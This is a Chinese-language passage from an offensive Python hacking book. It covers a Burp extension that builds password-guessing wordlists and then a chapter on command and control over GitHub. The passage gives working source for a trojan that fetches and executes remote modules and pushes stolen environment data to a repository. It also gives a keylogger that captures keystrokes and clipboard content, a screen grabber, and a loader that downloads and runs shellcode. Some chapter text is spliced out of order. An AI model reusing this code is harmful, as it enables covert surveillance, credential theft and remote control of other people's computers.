使用与模糊测试扩展相同的步骤来使必应搜索扩展工作。加载后，浏览到 http://testphp.vulnweb.com/，然后右键单击你刚刚发出的GET请求。如果扩展加载正确，你应该会看到菜单选项**发送到必应**，如图6-9所示。

![](img/caf3a3e41b8be56370380ed47da722a5_112_0.png)

当你点击此菜单选项时，根据你加载扩展时选择的输出，你应该开始看到来自必应的结果，如图6-10所示。

![](img/caf3a3e41b8be56370380ed47da722a5_113_0.png)

图6-10：我们的扩展提供来自必应API搜索的输出

如果你点击Burp中的**目标**选项卡，然后选择**范围**，你会看到新项目自动添加到我们的目标范围中，如图6-11所示。目标范围将攻击、爬虫和扫描等活动限制在仅定义的主机上。

![](img/caf3a3e41b8be56370380ed47da722a5_114_0.png)

图6-11：显示发现的主机如何自动添加到Burp的目标范围

### 将网站内容转化为密码金矿

很多时候，安全归结为一件事：用户密码。这很可悲，但却是事实。更糟糕的是，当涉及到Web应用程序，尤其是定制应用程序时，发现未实现账户锁定的情况非常普遍。在其他情况下，未强制执行强密码。在这些情况下，像上一章那样的在线密码猜测会话可能正是获得网站访问权限的妙招。

在线密码猜测的诀窍是获得正确的词表。如果你赶时间，你无法测试1000万个密码，因此你需要能够创建针对特定网站的词表。当然，Kali Linux发行版中有爬虫网站并根据网站内容生成词表的脚本。不过，如果你已经使用Burp Spider爬取了该网站，为什么还要发送更多流量来生成词表呢？此外，这些脚本通常有大量命令行参数需要记忆。如果你和我一样，你已经记住了足够多的命令行参数来给朋友留下深刻印象，所以让Burp来承担繁重的工作吧。

# 7
## GITHUB 命令与控制

构建一个可靠的木马框架时，最具挑战性的方面之一是如何异步地控制、更新已部署的植入体并从中接收数据。拥有一个相对通用的方法来向远程木马推送代码至关重要。这种灵活性不仅是为了控制木马以执行不同任务，还因为你可能拥有针对目标操作系统的特定代码。

因此，尽管多年来黑客们已经使用了许多富有创意的命令与控制手段，比如 IRC 甚至 Twitter，但我们将尝试使用一个专为代码设计的服务。我们将使用 GitHub 来存储植入体的配置信息、窃取的数据，以及植入体执行任务所需的任何模块。我们还将探讨如何破解 Python 的原生库导入机制，以便在你创建新的木马模块时，你的植入体可以自动尝试直接从你的仓库中检索这些模块及其依赖库。请记住，你与 GitHub 之间的流量将通过 SSL 加密，而且据我所知，很少有企业会主动屏蔽 GitHub 本身。

打开 *bhp_wordlist.py* 并编写以下代码。

```python
from burp import IBurpExtender
from burp import IContextMenuFactory

from javax.swing import JMenuItem
from java.util import List, ArrayList
from java.net import URL

import re
from datetime import datetime
from HTMLParser import HTMLParser

class TagStripper(HTMLParser):
    def __init__(self):
        HTMLParser.__init__(self)
        self.page_text = []

    def handle_data(self, data):
        self.page_text.append(data)

    def handle_comment(self, data):
        self.handle_data(data)

    def strip(self, html):
        self.feed(html)
        return " ".join(self.page_text)

class BurpExtender(IBurpExtender, IContextMenuFactory):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers   = callbacks.getHelpers()
        self.context    = None
        self.hosts      = set()

        # Start with something we know is common
        self.wordlist   = set(["password"])

        # we set up our extension
        callbacks.setExtensionName("BHP Wordlist")
        callbacks.registerContextMenuFactory(self)

        return

    def createMenuItems(self, context_menu):
        self.context = context_menu
        menu_list = ArrayList()
        menu_list.add(JMenuItem("Create Wordlist",
            actionPerformed=self.wordlist_menu))

        return menu_list
```

这个代码清单中的代码现在应该相当熟悉了。我们首先导入所需的模块。一个辅助的 `TagStripper` 类将允许我们从稍后处理的 HTTP 响应中剥离 HTML 标签。它的 `handle_data` 函数将页面文本存储在一个成员变量中 ❶。我们还定义了 `handle_comment`，因为我们希望存储在开发者注释中的单词也能被添加到我们的密码列表中。在底层，`handle_comment` 只是调用 `handle_data` ❷（以防我们将来想改变处理页面文本的方式）。

`strip` 函数将 HTML 代码提供给基类 `HTMLParser`，并返回生成的页面文本 ❸，这在后面会派上用场。其余部分几乎与我们刚刚完成的 *bhp_bing.py* 脚本的开头完全相同。目标仍然是在 Burp UI 中创建一个上下文菜单项。这里唯一的新内容是，我们将单词列表存储在一个集合中，这确保了我们在处理过程中不会引入重复的单词。我们用每个人都喜欢的密码 "password" 来初始化这个集合 ❹，以确保它最终出现在我们的最终列表中。

现在，让我们添加逻辑，从 Burp 中获取选定的 HTTP 流量并将其转换为基础单词列表。

```python
def wordlist_menu(self,event):

    # grab the details of what the user clicked
    http_traffic = self.context.getSelectedMessages()

    for traffic in http_traffic:
        http_service  = traffic.getHttpService()
        host          = http_service.getHost()

        self.hosts.add(host)

        http_response = traffic.getResponse()

        if http_response:
            self.get_words(http_response)

    self.display_wordlist()
    return

def get_words(self, http_response):

    headers, body = http_response.tostring().split('\r\n\r\n', 1)

    # skip non-text responses
    if headers.lower().find("content-type: text") == -1:
        return

    tag_stripper = TagStripper()
    page_text = tag_stripper.strip(body)

    words = re.findall("[a-zA-Z]\w{2,}", page_text)

    for word in words:

        # filter out long strings
        if len(word) <= 12:
            self.wordlist.add(word.lower())

    return
```

我们的首要任务是定义 `wordlist_menu` 函数，这是我们的菜单点击处理程序。它保存响应主机的名称 ❶ 以备后用，然后获取 HTTP 响应并将其提供给我们的 `get_words` 函数 ❷。从那里，`get_words` 将消息头与消息体分开，检查以确保我们只处理基于文本的响应 ❸。我们的 `TagStripper` 类 ❹ 从页面文本的其余部分剥离 HTML 代码。我们使用正则表达式查找所有以字母字符开头，后跟两个或更多“单词”字符的单词 ❺。经过最终筛选后，成功的单词以小写形式保存到 `wordlist` 中 ❻。

现在，让我们通过赋予脚本处理和显示捕获的单词列表的能力来完善它。

```python
def mangle(self, word):
    year    = datetime.now().year
    suffixes = ["", "1", "!", year]
    mangled  = []

    for password in (word, word.capitalize()):
        for suffix in suffixes:
            mangled.append("%s%s" % (password, suffix))

    return mangled

def display_wordlist(self):

    print "#!comment: BHP Wordlist for site(s) %s" % ", ".join(self.hosts)

    for word in sorted(self.wordlist):
        for password in self.mangle(word):
            print password

    return
```

非常好！`mangle` 函数接受一个基础单词，并根据一些常见的密码创建“策略”将其转换为多个密码猜测。在这个简单的例子中，我们创建了一个后缀列表，将其附加到基础单词的末尾，包括当前年份 ❶。接下来，我们遍历每个后缀并将其添加到基础单词 ❷ 以创建一个独特的密码尝试。为了保险起见，我们再用基础单词的首字母大写版本进行一次循环。在 `display_wordlist` 函数中，我们打印一个“John the Ripper”风格的注释 ❸，以提醒我们使用了哪些网站来生成此单词列表。然后我们处理每个基础单词并打印结果。是时候试试这个小工具了。

### 试运行

点击 Burp 中的 **Extender** 选项卡，点击 **Add** 按钮，并使用与我们之前扩展相同的步骤来使 Wordlist 扩展工作。加载后，浏览到 http://testphp.vulnweb.com/。

在站点地图窗格中右键单击该站点，然后选择 **Spider this host**，如图 6-12 所示。

![图 6-12：使用 Burp 爬取主机](img/caf3a3e41b8be56370380ed47da722a5_118_0.png)

图 6-12：使用 Burp 爬取主机

在 Burp 访问了目标站点上的所有链接后，在右上角窗格中选择所有请求，右键单击它们以打开上下文菜单，然后选择 **Create Wordlist**，如图 6-13 所示。

![图 6-13：将请求发送到 BHP Wordlist 扩展](img/caf3a3e41b8be56370380ed47da722a5_119_0.png)

图 6-13：将请求发送到 BHP Wordlist 扩展

现在检查扩展的输出选项卡。在实践中，我们会将其输出保存到文件中，但为了演示目的，我们在 Burp 中显示单词列表，如图 6-14 所示。

你现在可以将此列表反馈给 Burp Intruder 以执行实际的密码猜测攻击。

![图 6-14：基于目标网站内容的密码列表](img/caf3a3e41b8be56370380ed47da722a5_120_0.png)

图 6-14：基于目标网站内容的密码列表

我们现在已经演示了 Burp API 的一小部分，包括能够生成我们自己的攻击载荷以及构建与 Burp UI 交互的扩展。在渗透测试期间，你经常会遇到特定的问题或自动化需求，而 Burp Extender API 提供了一个出色的接口，让你可以通过编码来解决困境，或者至少让你不必不断地将捕获的数据从 Burp 复制粘贴到另一个工具。

在本章中，我们向你展示了如何构建一个优秀的侦察工具来添加到你的 Burp 工具包中。目前，这个扩展只从 Bing 检索前 20 个结果，因此作为作业，你可以尝试发出额外的请求以确保检索到所有结果。这将需要阅读一些关于 Bing API 的资料，并编写一些代码来处理更大的结果集。当然，然后你可以告诉 Burp spider 爬取你发现的每个新站点，并自动寻找漏洞！

需要注意的一点是，我们将使用一个公共仓库来执行此测试；如果你愿意花钱，可以获取一个私有仓库，这样窥探的眼睛就无法看到你的操作。此外，你所有的模块、配置和数据都可以使用公钥/私钥对进行加密，我将在第9章中演示这一点。让我们开始吧！

### 设置 GitHub 账户

如果你还没有 GitHub 账户，请前往 GitHub.com 注册，并创建一个名为 chapter7 的新仓库。接下来，你需要安装 Python GitHub API 库¹，以便自动化与你的仓库交互。你可以通过命令行执行以下操作来完成安装：

```
pip install github3.py
```

如果你还没有安装 git 客户端，请现在安装。我在 Linux 机器上进行开发，但它在任何平台上都可以工作。现在让我们为我们的仓库创建一个基本结构。在命令行上执行以下操作，如果你使用 Windows，请根据需要进行调整：

```
$ mkdir trojan
$ cd trojan
$ git init
$ mkdir modules
$ mkdir config
$ mkdir data
$ touch modules/.gitignore
$ touch config/.gitignore
$ touch data/.gitignore
$ git add .
$ git commit -m "Adding repo structure for trojan."
$ git remote add origin https://github.com/<yourusername>/chapter7.git
$ git push origin master
```

在这里，我们创建了仓库的初始结构。config 目录存放配置文件，这些文件将为每个木马唯一标识。当你部署木马时，你希望每个木马执行不同的任务，每个木马将检出其唯一的配置文件。modules 目录包含你希望木马获取并执行的任何模块化代码。我们将实现一个特殊的导入技巧，允许我们的木马直接从 GitHub 仓库导入库。这种远程加载能力还将允许你将第三方库存储在 GitHub 中，这样你就不必每次添加新功能或依赖项时都重新编译木马。data 目录是木马将签入任何收集的数据、击键记录、屏幕截图等的地方。现在让我们创建一些简单的模块和一个示例配置文件。

1. 该库托管的仓库在这里：https://github.com/copitux/python-github3/。

### 创建模块

在后面的章节中，你将对你的木马进行一些恶意操作，例如记录击键和截取屏幕截图。但首先，让我们创建一些我们可以轻松测试和部署的简单模块。在 modules 目录中打开一个新文件，将其命名为 *dirlister.py*，并输入以下代码：

```
import os

def run(**args):
    print "[*] In dirlister module."
    files = os.listdir(".")
    return str(files)
```

这段小代码片段只是公开了一个 `run` 函数，该函数列出当前目录中的所有文件，并将该列表作为字符串返回。你开发的每个模块都应该公开一个 `run` 函数，该函数接受可变数量的参数。这使你能够以相同的方式加载每个模块，并留有足够的扩展性，以便你可以自定义配置文件以将参数传递给模块（如果你愿意的话）。

现在让我们创建另一个名为 *environment.py* 的模块。

```
import os

def run(**args):
    print "[*] In environment module."
    return str(os.environ)
```

此模块只是检索木马执行所在的远程机器上设置的任何环境变量。现在让我们将此代码推送到我们的 GitHub 仓库，以便我们的木马可以使用它。从命令行，在你的主仓库目录中输入以下代码：

```
$ git add .
$ git commit -m "Adding new modules"
$ git push origin master
Username: *******
Password: *******
```

然后你应该会看到你的代码被推送到你的 GitHub 仓库；请随时登录你的账户并仔细检查！这正是你将来可以继续开发代码的方式。我将更复杂模块的集成留给你作为作业。如果你部署了数百个木马，你可以将新模块推送到你的 GitHub 仓库，并通过在本地版本的木马配置文件中启用新模块来进行质量保证。这样，你可以在你控制的虚拟机或主机硬件上进行测试，然后再让你的远程木马之一获取代码并使用它。

### 木马配置

我们希望能够让木马在一段时间内执行某些操作。这意味着我们需要一种方法来告诉它要执行哪些操作，以及哪些模块负责执行这些操作。使用配置文件可以给我们这种控制级别，它还使我们能够有效地让木马休眠（通过不给它任何任务），如果我们选择这样做的话。你部署的每个木马都应该有一个唯一的标识符，这样你既可以对检索到的数据进行排序，也可以控制哪个木马执行特定任务。我们将配置木马在 *config* 目录中查找 *TROJANID.json*，该文件将返回一个简单的 JSON 文档，我们可以解析出来，转换为 Python 字典，然后使用。JSON 格式也使得更改配置选项变得容易。进入你的 *config* 目录，创建一个名为 *abc.json* 的文件，内容如下：

```
[
    {
        "module" : "dirlister"
    },
    {
        "module" : "environment"
    }
]
```

这只是我们希望远程木马运行的模块的简单列表。稍后你将看到我们如何读取此 JSON 文档，然后遍历每个选项以加载这些模块。当你构思模块想法时，你可能会发现包含额外的配置选项很有用，例如执行持续时间、运行所选模块的次数或要传递给模块的参数。进入命令行，从你的主仓库目录发出以下命令。

```
$ git add .
$ git commit -m "Adding simple config."
$ git push origin master
Username: *******
Password: *******
```

这个配置文档非常简单。你提供一个字典列表，告诉木马要导入和运行哪些模块。当你构建框架时，你可以在这些配置选项中添加额外的功能，包括数据渗出方法，正如我在第9章中向你展示的那样。现在你有了配置文件和一些要运行的简单模块，你将开始构建主要的木马部分。

### 构建一个 GitHub 感知的木马

现在我们将创建主要的木马，它将从 GitHub 下拉配置选项和要运行的代码。第一步是构建必要的代码来处理连接、身份验证和与 GitHub API 的通信。让我们首先打开一个名为 *git_trojan.py* 的新文件，并输入以下代码：

```
import json
import base64
import sys
import time
import imp
import random
import threading
import Queue
import os

from github3 import login

trojan_id = "abc"

trojan_config = "%s.json" % trojan_id
data_path     = "data/%s/" % trojan_id
trojan_modules= []
configured     = False
task_queue     = Queue.Queue()
```

这只是一些简单的设置代码，包含必要的导入，这应该会使我们编译后的木马整体大小相对较小。我说相对，是因为大多数使用 py2exe² 编译的 Python 二进制文件大约为 7MB。唯一需要注意的是 trojan_id 变量 ❶，它唯一标识此木马。如果你将此技术扩展到完整的僵尸网络，你将需要能够生成木马、设置其 ID、自动创建一个推送到 GitHub 的配置文件，然后将木马编译成可执行文件。不过，我们今天不会构建僵尸网络；我会让你的想象力来完成这项工作。

现在让我们将相关的 GitHub 代码放到位。

```
def connect_to_github():
    gh = login(username="yourusername",password="yourpassword")
    repo   = gh.repository("yourusername","chapter7")
    branch = repo.branch("master")

    return gh,repo,branch
```

2. 你可以在这里查看 py2exe：http://www.py2exe.org/。

def get_file_contents(filepath):

    gh,repo,branch = connect_to_github()
    tree = branch.commit.commit.tree.recurse()

    for filename in tree.tree:

        if filepath in filename.path:
            print "[*] Found file %s" % filepath
            blob = repo.blob(filename._json_data['sha'])
            return blob.content

    return None

def get_trojan_config():
    global configured
    config_json = get_file_contents(trojan_config)
    config       = json.loads(base64.b64decode(config_json))
    configured   = True

    for task in config:

        if task['module'] not in sys.modules:

            exec("import %s" % task['module'])

    return config

def store_module_result(data):

    gh,repo,branch = connect_to_github()
    remote_path = "data/%s/%d.data" % (trojan_id,random.randint(1000,100000))
    repo.create_file(remote_path,"Commit message",base64.b64encode(data))

    return

这四个函数代表了木马与GitHub之间的核心交互。`connect_to_github`函数仅负责将用户认证到仓库，并获取当前仓库和分支对象供其他函数使用。请记住，在实际场景中，你需要尽可能地混淆这个认证过程。你可能还需要考虑根据访问控制，每个木马在你的仓库中能访问什么，这样如果木马被发现，别人就无法删除你所有已检索的数据。`get_file_contents`函数负责从远程仓库抓取文件，然后在本地读取其内容。这既用于读取配置选项，也用于读取模块源代码。`get_trojan_config`函数负责从仓库检索远程配置文档，以便你的木马知道要运行哪些模块。最后一个函数`store_module_result`用于推送你在目标机器上收集到的任何数据。现在，让我们创建一个导入黑客程序，从我们的GitHub仓库导入远程文件。

### 黑客Python的导入功能

如果你已经读到了本书的这一部分，你就知道我们使用Python的导入功能来引入外部库，以便使用其中包含的代码。我们希望为我们的木马做同样的事情，但除此之外，我们还想确保，如果我们引入一个依赖项（如Scapy或netaddr），我们的木马会使该模块对所有后续引入的模块可用。Python允许我们将自己的功能插入到其导入模块的方式中，这样如果一个模块在本地找不到，我们的导入类就会被调用，这将允许我们从仓库远程检索库。这是通过向`sys.meta_path`列表添加一个自定义类来实现的。³ 现在，让我们通过添加以下代码来创建一个自定义加载类：

```
class GitImporter(object):
    def __init__(self):
        self.current_module_code = ""

    def find_module(self,fullname,path=None):
        if configured:
            print "[*] Attempting to retrieve %s" % fullname
            new_library = get_file_contents("modules/%s" % fullname)

            if new_library is not None:
                self.current_module_code = base64.b64decode(new_library)
                return self

        return None

    def load_module(self,name):
        module = imp.new_module(name)
        exec self.current_module_code in module.__dict__
        sys.modules[name] = module

        return module
```

每次解释器尝试加载一个不可用的模块时，我们的`GitImporter`类就会被使用。首先调用`find_module`函数来尝试定位模块。我们将这个调用传递给我们的远程文件加载器❶，如果我们能在仓库中找到该文件，我们就对代码进行base64解码并将其存储在我们的类中❷。通过返回`self`，我们向Python解释器表明我们找到了该模块，然后它就可以调用我们的`load_module`函数来实际加载它。我们使用原生的`imp`模块首先创建一个新的空白模块对象❸，然后我们将从GitHub检索到的代码塞入其中❹。最后一步是将我们新创建的模块插入到`sys.modules`列表❺中，以便任何未来的导入调用都能找到它。现在，让我们为木马收尾并试运行一下。

> 3. Karol Kuczmarski撰写的一篇关于此过程的精彩解释可以在这里找到：http://xion.org.pl/2012/05/06/hacking-python-imports/.

```
def module_runner(module):
    task_queue.put(1)
    result = sys.modules[module].run()
    task_queue.get()

    # store the result in our repo
    store_module_result(result)

    return

# main trojan loop
sys.meta_path = [GitImporter()]

while True:
    if task_queue.empty():
        config = get_trojan_config()
        for task in config:
            t = threading.Thread(target=module_runner,args=(task['module'],))
            t.start()
            time.sleep(random.randint(1,10))

    time.sleep(random.randint(1000,10000))
```

我们首先确保在开始应用程序的主循环之前添加我们的自定义模块导入器❸。第一步是从仓库获取配置文件❹，然后我们在自己的线程中启动模块❺。当我们在`module_runner`函数中时，我们只需调用模块的`run`函数❶来启动其代码。当它运行完成后，我们应该得到一个字符串形式的结果，然后我们将其推送到我们的仓库❷。我们的木马随后会休眠一段随机时间，以试图挫败任何网络模式分析。当然，你可以创建大量到Google.com或其他任何网站的流量，以试图掩盖你的木马在做什么。现在，让我们试运行一下！

### 试运行

好了！让我们通过从命令行运行它来试运行这个东西。

> 警告：如果你的文件或环境变量中有敏感信息，请记住，如果没有私有仓库，这些信息将会上载到GitHub供全世界查看。别说我没警告过你——当然，你可以使用第9章中的一些加密技术。

```
$ python git_trojan.py
[*] Found file abc.json
[*] Attempting to retrieve dirlister
[*] Found file modules/dirlister
[*] Attempting to retrieve environment
[*] Found file modules/environment
[*] In dirlister module
[*] In environment module.
```

完美。它连接到了我的仓库，检索了配置文件，拉取了我们在配置文件中设置的两个模块，并运行了它们。
现在，如果你从木马目录退回到命令行，输入：

```
$ git pull origin master
From https://github.com/blackhatpythonbook/chapter7
 * branch            master     -> FETCH_HEAD
Updating f4d9c1d..5225fdf
Fast-forward
 data/abc/29008.data | 1 +
 data/abc/44763.data | 1 +
 2 files changed, 2 insertions(+), 0 deletions(-)
 create mode 100644 data/abc/29008.data
 create mode 100644 data/abc/44763.data
```

太棒了！我们的木马签入了两个运行模块的结果。
你可以对这种核心命令与控制技术进行许多改进和增强。对你所有的模块、配置和窃取的数据进行加密将是一个好的开始。如果你要进行大规模感染，还需要自动化后端管理，包括拉取数据、更新配置文件以及部署新的木马。随着你添加越来越多的功能，你还需要扩展Python加载动态和编译库的方式。现在，让我们致力于创建一些独立的木马任务，至于将它们集成到你的新GitHub木马中，就留给你自己了。

# 8

## WINDOWS上的常见木马任务

当你部署一个木马时，你想执行一些常见任务：捕获按键、截屏以及执行shellcode以提供与CANVAS或Metasploit等工具的交互式会话。本章重点介绍这些任务。我们将以一些沙箱检测技术作为结束，以确定我们是否在防病毒或取证沙箱中运行。这些模块将易于修改，并且可以在我们的木马框架内工作。在后面的章节中，我们将探讨中间人浏览器风格的攻击和权限提升技术，你可以使用你的木马来部署这些技术。每种技术都有其自身的挑战以及被最终用户或防病毒解决方案发现的概率。我建议你在植入木马后仔细建模你的目标，以便你可以在实验室中测试模块，然后再在实际目标上尝试它们。让我们从创建一个简单的键盘记录器开始。

### 为乐趣与击键而记录键盘

键盘记录是书中最古老的技巧之一，至今仍以各种隐蔽程度被使用。攻击者仍在使用它，因为它在捕获凭证或对话等敏感信息方面极其有效。

一个名为 PyHook¹ 的优秀 Python 库使我们能够轻松捕获所有键盘事件。它利用了 Windows 原生函数 `SetWindowsHookEx`，该函数允许你安装一个用户定义的函数，以便在特定的 Windows 事件发生时被调用。通过为键盘事件注册一个钩子，我们能够捕获目标发出的所有按键。除此之外，我们还想确切知道他们是在哪个进程中执行这些按键操作，以便确定何时输入了用户名、密码或其他有用的信息片段。PyHook 为我们处理了所有底层编程工作，这使得按键记录器的核心逻辑留给我们自己实现。让我们打开 *keylogger.py* 并添加一些基础代码：

```python
from ctypes import *
import pythoncom
import pyHook
import win32clipboard

user32 = windll.user32
kernel32 = windll.kernel32
psapi = windll.psapi
current_window = None

def get_current_process():
    # get a handle to the foreground window
    hwnd = user32.GetForegroundWindow()

    # find the process ID
    pid = c_ulong(0)
    user32.GetWindowThreadProcessId(hwnd, byref(pid))

    # store the current process ID
    process_id = "%d" % pid.value

    # grab the executable
    executable = create_string_buffer("\x00" * 512)
    h_process = kernel32.OpenProcess(0x400 | 0x10, False, pid)

    psapi.GetModuleBaseNameA(h_process, None, byref(executable), 512)

    # now read its title
    window_title = create_string_buffer("\x00" * 512)
    length = user32.GetWindowTextA(hwnd, byref(window_title), 512)

    # print out the header if we're in the right process
    print
    print "[ PID: %s - %s - %s ]" % (process_id, executable.value, window_title.value)
    print

    # close handles
    kernel32.CloseHandle(hwnd)
    kernel32.CloseHandle(h_process)
```

1. 在此下载 PyHook：http://sourceforge.net/projects/pyhook/。

好了！我们刚刚添加了一些辅助变量和一个函数，该函数将捕获活动窗口及其关联的进程 ID。我们首先调用 `GetForeGroundWindow` ❶，它返回目标桌面上活动窗口的句柄。接下来，我们将该句柄传递给 `GetWindowThreadProcessId` ❷ 函数以检索窗口的进程 ID。然后我们打开该进程 ❸，并使用生成的进程句柄找到该进程的实际可执行文件名 ❹。最后一步是使用 `GetWindowTextA` ❺ 函数获取窗口标题栏的完整文本。在辅助函数的末尾，我们以漂亮的标题格式输出所有信息 ❻，这样你就可以清楚地看到哪些按键对应哪个进程和窗口。现在，让我们把按键记录器的核心部分放进去以完成它。

```python
def KeyStroke(event):

    global current_window

    # check to see if target changed windows
    if event.WindowName != current_window:
        current_window = event.WindowName
        get_current_process()

    # if they pressed a standard key
    if event.Ascii > 32 and event.Ascii < 127:
        print chr(event.Ascii),
    else:
        # if [Ctrl-V], get the value on the clipboard
        if event.Key == "V":

            win32clipboard.OpenClipboard()
            pasted_value = win32clipboard.GetClipboardData()
            win32clipboard.CloseClipboard()

            print "[PASTE] - %s" % (pasted_value),

        else:

            print "[%s]" % event.Key,

    # pass execution to next hook registered
    return True
```

```python
# create and register a hook manager
kl = pyHook.HookManager()
kl.KeyDown = KeyStroke

# register the hook and execute forever
kl.HookKeyboard()
pythoncom.PumpMessages()
```

这就是你需要的全部！我们定义了 PyHook 的 `HookManager` ❹，然后将 `KeyDown` 事件绑定到我们用户定义的回调函数 `KeyStroke` ❺。接着我们指示 PyHook 钩住所有按键 ❻ 并继续执行。每当目标按下键盘上的一个键时，我们的 `KeyStroke` 函数就会被调用，事件对象作为其唯一参数。我们做的第一件事是检查用户是否更改了窗口 ❼，如果是，我们获取新窗口的名称和进程信息。然后我们查看发出的按键 ❽，如果它在 ASCII 可打印范围内，我们就直接打印出来。如果它是一个修饰键（如 SHIFT、CTRL 或 ALT 键）或任何其他非标准键，我们就从事件对象中获取键名。我们还检查用户是否正在执行粘贴操作 ❾，如果是，我们就转储剪贴板的内容。回调函数通过返回 `True` 来结束，以允许链中的下一个钩子（如果有的话）处理事件。让我们运行它试试！

### 试运行

测试我们的键盘记录器很容易。只需运行它，然后正常使用 Windows。尝试使用你的网页浏览器、计算器或任何其他应用程序，并在终端中查看结果。下面的输出看起来会有点奇怪，这只是由于书籍中的格式问题。

```
C:\>python keylogger-hook.py

[ PID: 3836 - cmd.exe - C:\WINDOWS\system32\cmd.exe -
c:\Python27\python.exe key logger-hook.py ]

t e s t

[ PID: 120 - IEXPLORE.EXE - Bing - Microsoft Internet Explorer ]

w w w . n o s t a r c h . c o m [Return]

[ PID: 3836 - cmd.exe - C:\WINDOWS\system32\cmd.exe -
c:\Python27\python.exe key logger-hook.py ]

[Lwin] r

[ PID: 1944 - Explorer.EXE - Run ]

c a l c [Return]

[ PID: 2848 - calc.exe - Calculator ]

1 [lshift] + 1 =
```

你可以看到，我在运行键盘记录器脚本的主窗口中输入了单词 *test*。然后我启动了 Internet Explorer，浏览到 *www.nostarch.com*，并运行了其他一些应用程序。我们现在可以放心地说，我们的键盘记录器可以添加到我们的木马技巧库中了！让我们继续学习截屏。

### 截屏

大多数恶意软件和渗透测试框架都包含对远程目标进行截屏的功能。这可以帮助捕获图像、视频帧或其他你可能无法通过数据包捕获或键盘记录器看到的敏感数据。幸运的是，我们可以使用 PyWin32 包（参见第 138 页的“安装先决条件”）来对 Windows API 进行原生调用以获取它们。

截屏工具将使用 Windows 图形设备接口 (GDI) 来确定必要的属性，例如屏幕总大小，并捕获图像。一些截屏软件只会捕获当前活动窗口或应用程序的图片，但在我们的案例中，我们想要整个屏幕。让我们开始吧。打开 *screenshotter.py* 并添加以下代码：

```python
import win32gui
import win32ui
import win32con
import win32api

# grab a handle to the main desktop window
hdesktop = win32gui.GetDesktopWindow()

# determine the size of all monitors in pixels
width = win32api.GetSystemMetrics(win32con.SM_CXVIRTUALSCREEN)
height = win32api.GetSystemMetrics(win32con.SM_CYVIRTUALSCREEN)
left = win32api.GetSystemMetrics(win32con.SM_XVIRTUALSCREEN)
top = win32api.GetSystemMetrics(win32con.SM_YVIRTUALSCREEN)

# create a device context
desktop_dc = win32gui.GetWindowDC(hdesktop)
img_dc = win32ui.CreateDCFromHandle(desktop_dc)

# create a memory based device context
mem_dc = img_dc.CreateCompatibleDC()

# create a bitmap object
screenshot = win32ui.CreateBitmap()
screenshot.CreateCompatibleBitmap(img_dc, width, height)
mem_dc.SelectObject(screenshot)

# copy the screen into our memory device context
mem_dc.BitBlt((0, 0), (width, height), img_dc, (left, top), win32con.SRCCOPY)

# save the bitmap to a file
screenshot.SaveBitmapFile(mem_dc, 'c:\WINDOWS\Temp\screenshot.bmp')

# free our objects
mem_dc.DeleteDC()
win32gui.DeleteObject(screenshot.GetHandle())
```

让我们回顾一下这个小脚本的功能。首先，我们获取整个桌面的句柄 ❶，这包括跨多个显示器的整个可见区域。然后我们确定屏幕的大小 ❷，以便我们知道截屏所需的尺寸。我们使用 `GetWindowDC` ❸ 函数调用创建一个设备上下文²，并传入桌面的句柄。接下来，我们需要创建一个基于内存的设备上下文 ❹，我们将在其中存储图像捕获，直到将位图字节存储到文件中。然后我们创建一个位图对象 ❺，该对象设置为桌面的设备上下文。`SelectObject` 调用然后将基于内存的设备上下文设置为指向我们正在捕获的位图对象。我们使用 `BitBlt` ❻ 函数对桌面图像进行逐位复制，并将其存储在基于内存的上下文中。可以将其视为 GDI 对象的 `memcpy` 调用。最后一步是将此图像转储到磁盘 ❼。这个脚本很容易测试：只需从命令行运行它，然后检查 `C:\WINDOWS\Temp` 目录中的 `screenshot.bmp` 文件。让我们继续学习执行 shellcode。

### Pythonic Shellcode 执行

可能有那么一个时刻，你希望能够与你的目标机器之一进行交互，或者使用你最喜欢的渗透测试或漏洞利用框架中的一个强大的新漏洞利用模块。这通常——尽管并非总是——需要某种形式的 shellcode 执行。为了执行原始 shellcode，我们只需要在内存中创建一个缓冲区，并使用 `ctypes` 模块创建一个指向该内存的函数指针并调用该函数。在我们的案例中，我们将使用 `urllib2` 从 Web 服务器以 base64 格式获取 shellcode，然后执行它。让我们开始吧！打开 `shell_exec.py` 并输入以下代码：

```python
import urllib2
import ctypes
import base64
```

2. 要了解有关设备上下文和 GDI 编程的所有信息，请访问此处的 MSDN 页面：http://msdn.microsoft.com/en-us/library/windows/desktop/dd183553(v=vs.85).aspx。

### 从我们的网络服务器获取shellcode
url = "http://localhost:8000/shellcode.bin"
response = urllib2.urlopen(url)

# 从base64解码shellcode
shellcode = base64.b64decode(response.read())

# 在内存中创建一个缓冲区
shellcode_buffer = ctypes.create_string_buffer(shellcode, len(shellcode))

# 为我们的shellcode创建一个函数指针
shellcode_func = ctypes.cast(shellcode_buffer, ctypes.CFUNCTYPE(ctypes.c_void_p))

# 调用我们的shellcode
shellcode_func()

这有多棒？我们首先从网络服务器获取base64编码的shellcode ❶。然后我们分配一个缓冲区❷来保存解码后的shellcode。ctypes的cast函数允许我们将缓冲区强制转换为函数指针❸，这样我们就可以像调用任何普通Python函数一样调用shellcode。最后，我们调用函数指针，这会导致shellcode执行❹。

### 实际测试

你可以手动编写一些shellcode，或者使用你喜欢的渗透测试框架（如CANVAS或Metasploit³）来为你生成。在我的案例中，我为CANVAS选择了一些Windows x86回调shellcode。将原始shellcode（不是字符串缓冲区！）存储在你的Linux机器的`/tmp/shellcode.raw`中，并运行以下命令：

```
justin$ base64 -i shellcode.raw > shellcode.bin
justin$ python -m SimpleHTTPServer
Serving HTTP on 0.0.0.0 port 8000 ...
```

我们只是使用标准的Linux命令行对shellcode进行了base64编码。接下来的小技巧是使用SimpleHTTPServer模块，将你当前的工作目录（在我们的例子中是`/tmp/`）作为其网站根目录。任何对文件的请求都会自动为你提供服务。现在将你的`shell_exec.py`脚本放入你的Windows虚拟机并执行它。你应该会在你的Linux终端看到以下内容：

```
192.168.112.130 - - [12/Jan/2014 21:36:30] "GET /shellcode.bin HTTP/1.1" 200 -
```

3. 由于CANVAS是一个商业工具，请查看此教程以生成Metasploit有效载荷：http://www.offensive-security.com/metasploit-unleashed/Generating_Payloads。

这表明你的脚本已经从你使用SimpleHTTPServer模块设置的简单网络服务器中获取了shellcode。如果一切顺利，你将收到一个返回到你框架的shell，并弹出calc.exe，或者显示一个消息框，或者执行你的shellcode被编译用于的任何操作。

### 沙箱检测

